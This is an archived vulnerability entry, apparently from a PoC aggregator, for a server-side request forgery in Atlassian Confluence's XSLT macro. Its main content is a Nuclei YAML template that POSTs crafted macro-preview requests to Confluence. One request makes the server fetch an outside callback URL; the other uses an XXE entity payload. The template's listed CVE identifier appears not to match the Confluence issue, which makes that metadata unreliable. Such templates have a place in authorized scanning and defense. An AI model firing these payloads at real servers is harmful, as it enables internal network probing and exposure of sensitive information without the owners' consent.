---
title: 'confluence-xslt-macro-ssrf: Atlassian Confluence XSLT Macro - Server-Side Request Forgery'
cve: ''
severity: 高危
type: ''
vendor: atlassian
product: Confluence XSLT Macro
published: '2026-02-03'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/confluence-xslt-macro-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/6DNVmFLx_js0QYvxZ3XMuHOcsWQESyyeRAjIk4kQb-SurSKH_eMchoyJHzlPo3S5qDSLXOiKtWNtbf03HiELuAbQTbpDV4SHunRhj-BY-a69yfmYy3a8TCUgC7LMOP3mHOwufcECtVE
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/confluence-xslt-macro-ssrf.yaml
- https://pentest-tools.com/vulnerabilities-exploits/atlassian-confluence-xslt-macro-server-side-request-forgery_28750
- https://jira.atlassian.com/browse/CONFSERVER-101489
- https://changes.detectify.com/en/now-testing-for-the-following-vulnerabilities-GXYLbxmi
- https://t3rry1ng.com/blog/nuclei-poc-2026-01-30
---

# confluence-xslt-macro-ssrf: Atlassian Confluence XSLT Macro - Server-Side Request Forgery

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6DNVmFLx_js0QYvxZ3XMuHOcsWQESyyeRAjIk4kQb-SurSKH_eMchoyJHzlPo3S5qDSLXOiKtWNtbf03HiELuAbQTbpDV4SHunRhj-BY-a69yfmYy3a8TCUgC7LMOP3mHOwufcECtVE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Confluence XSLT Macro
- **收录日期**：2026-02-03
- **PoC 状态**：Public

## 描述

Atlassian Confluence Data Center and Server include an XSLT macro feature that may be vulnerable to Server-Side Request Forgery (SSRF). By leveraging the ability of the XSLT macro to access external resources, attackers can potentially cause the server to make HTTP requests to arbitrary URLs. This can allow internal network scanning, access to sensitive systems, or exposure of internal information.

## PoC

```yaml
id: confluence-xslt-macro-ssrf

info:
  name: Atlassian Confluence XSLT Macro - Server-Side Request Forgery
  author: ritikchaddha
  severity: high
  description: |
    Atlassian Confluence Data Center and Server include an XSLT macro feature that may be vulnerable to Server-Side Request Forgery (SSRF). By leveraging the ability of the XSLT macro to access external resources, attackers can potentially cause the server to make HTTP requests to arbitrary URLs. This can allow internal network scanning, access to sensitive systems, or exposure of internal information.
  reference:
    - https://jira.atlassian.com/browse/CONFSERVER-101489
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 6.5
    cve-id: CVE-2024-29415
    cwe-id: CWE-611,CWE-918
  metadata:
    verified: true
    max-request: 2
    vendor: atlassian
    product: confluence
    fofa-query: icon_hash="-305179312"
  tags: cve,cve2024,confluence,atlassian,ssrf,xslt,macro,vuln

flow: http(1) || http(2)

http:
  - method: POST
    path:
      - "{{BaseURL}}/rest/tinymce/1/macro/preview"
      - "{{BaseURL}}/rest/api/content/macro/preview"

    headers:
      Content-Type: application/json

    body: |
      {
        "macro": {
          "name": "xslt",
          "body": "",
          "params": {
            "location": "http://{{interactsh-url}}/test.xsl"
          }
        }
      }

    matchers:
      - type: dsl
        dsl:
          - 'contains(body, "contextConfigLocation")'
          - 'contains(interactsh_protocol, "http")'
          - 'status_code == 200'
        condition: and

  - method: POST
    path:
      - "{{BaseURL}}/rest/tinymce/1/macro/preview"
      - "{{BaseURL}}/rest/api/content/macro/preview"

    headers:
      Content-Type: application/json

    body: |
      {
        "macro": {
          "name": "xslt",
          "body": "",
          "params": {
            "xml": "<!DOCTYPE foo [<!ENTITY xxe SYSTEM 'http://{{interactsh-url}}/test'>]><foo>&xxe;</foo>",
            "xslt": "<xsl:stylesheet version='1.0' xmlns:xsl='http://www.w3.org/1999/XSL/Transform'><xsl:template match='/'>Test</xsl:template></xsl:stylesheet>"
          }
        }
      }

    matchers:
      - type: dsl
        dsl:
          - 'contains(body, "contextConfigLocation")'
          - 'contains(interactsh_protocol, "http")'
          - 'status_code == 200'
        condition: and
# digest: 4a0a00473045022100f28f90ff1b0ca3170da1e6d4064c287685299f9eae602fd21b232efa5ddf62920220440b643ef5ea89a2c87b269a0855751cef190c490abbdb08cd97569a50280cd1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_confluence-xslt-macro-ssrf-atlassian-confluence-xslt-macro-server-side-request-forgery.yaml`](../../pocs/2026/2026_confluence-xslt-macro-ssrf-atlassian-confluence-xslt-macro-server-side-request-forgery.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/confluence-xslt-macro-ssrf.yaml
- https://pentest-tools.com/vulnerabilities-exploits/atlassian-confluence-xslt-macro-server-side-request-forgery_28750
- https://jira.atlassian.com/browse/CONFSERVER-101489
- https://changes.detectify.com/en/now-testing-for-the-following-vulnerabilities-GXYLbxmi
- https://t3rry1ng.com/blog/nuclei-poc-2026-01-30
